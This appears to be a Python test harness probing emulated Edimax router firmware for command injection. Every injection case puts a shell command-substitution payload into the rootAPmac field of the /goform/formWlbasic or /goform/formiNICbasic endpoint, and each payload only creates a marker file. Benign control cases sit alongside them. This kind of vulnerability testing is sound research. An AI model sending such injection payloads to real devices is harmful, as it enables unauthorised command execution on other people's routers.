import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-basic-rootmac-probe.json'
cases = []
payload = "x'$(touch /tmp/edimax_basic_rootmac_marker)'"
cases.append({'name':'formWlbasic_rootAPmac_inject','path':'/goform/formWlbasic','body':'doConnectTest=1&rootAPmac=' + p.q(payload),'markers':['/home/vboxuser/edimax-run-rootfs/tmp/edimax_basic_rootmac_marker']})
cases.append({'name':'formWlbasic_rootAPmac_normal_control','path':'/goform/formWlbasic','body':'doConnectTest=1&rootAPmac=AA:BB:CC:DD:EE:FF','markers':['/home/vboxuser/edimax-run-rootfs/tmp/edimax_basic_rootmac_marker']})
cases.append({'name':'formWlbasic_no_doConnectTest_control','path':'/goform/formWlbasic','body':'rootAPmac=' + p.q(payload),'markers':['/home/vboxuser/edimax-run-rootfs/tmp/edimax_basic_rootmac_marker']})
payload2 = "x'$(touch /tmp/edimax_inicbasic_rootmac_marker)'"
cases.append({'name':'formiNICbasic_rootAPmac_inject','path':'/goform/formiNICbasic','body':'rootAPmac=' + p.q(payload2),'markers':['/home/vboxuser/edimax-run-rootfs/tmp/edimax_inicbasic_rootmac_marker']})
cases.append({'name':'formiNICbasic_rootAPmac_normal_control','path':'/goform/formiNICbasic','body':'rootAPmac=AA:BB:CC:DD:EE:FF','markers':['/home/vboxuser/edimax-run-rootfs/tmp/edimax_inicbasic_rootmac_marker']})
p.CASES = cases
p.main()
